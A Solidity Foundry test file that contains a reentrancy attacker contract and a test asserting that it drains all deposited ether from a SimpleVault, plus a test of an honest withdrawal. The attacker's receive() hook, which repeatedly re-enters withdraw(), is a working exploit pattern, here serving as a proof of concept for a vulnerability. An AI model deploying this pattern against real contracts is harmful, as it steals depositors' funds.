// SPDX-License-Identifier: MIT
pragma solidity ^0.8.23;

import "forge-std/Test.sol";
import "../src/Vault.sol";

contract ReentrancyAttacker {
    SimpleVault public vault;
    uint256 public drainCount;

    constructor(SimpleVault _vault) {
        vault = _vault;
    }

    function attack() external payable {
        vault.deposit{value: 1 ether}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= 1 ether && drainCount < 10) {
            drainCount++;
            vault.withdraw();
        }
    }
}

contract VaultTest is Test {
    SimpleVault public vault;

    function setUp() public {
        vault = new SimpleVault();
        // Two honest users fund the vault with 5 ether each.
        vm.deal(address(0x1001), 5 ether);
        vm.deal(address(0x1002), 5 ether);
        vm.prank(address(0x1001));
        vault.deposit{value: 5 ether}();
        vm.prank(address(0x1002));
        vault.deposit{value: 5 ether}();
    }

    function testReentrancyDrainsVault() public {
        ReentrancyAttacker attacker = new ReentrancyAttacker(vault);
        vm.deal(address(attacker), 1 ether);
        uint256 vaultBefore = address(vault).balance; // 10 ether
        attacker.attack();
        // Attacker deposited 1 ether; the vault held 10 ether from honest
        // users, so a full drain pays the attacker 11 ether in total.
        assertEq(address(attacker).balance, vaultBefore + 1 ether, "attacker did not drain the vault");
        assertEq(address(vault).balance, 0, "vault not empty");
    }

    function testHonestWithdrawWorks() public {
        vm.prank(address(0x1001));
        vault.withdraw();
        assertEq(address(0x1001).balance, 5 ether);
        assertEq(vault.balances(address(0x1001)), 0);
    }
}
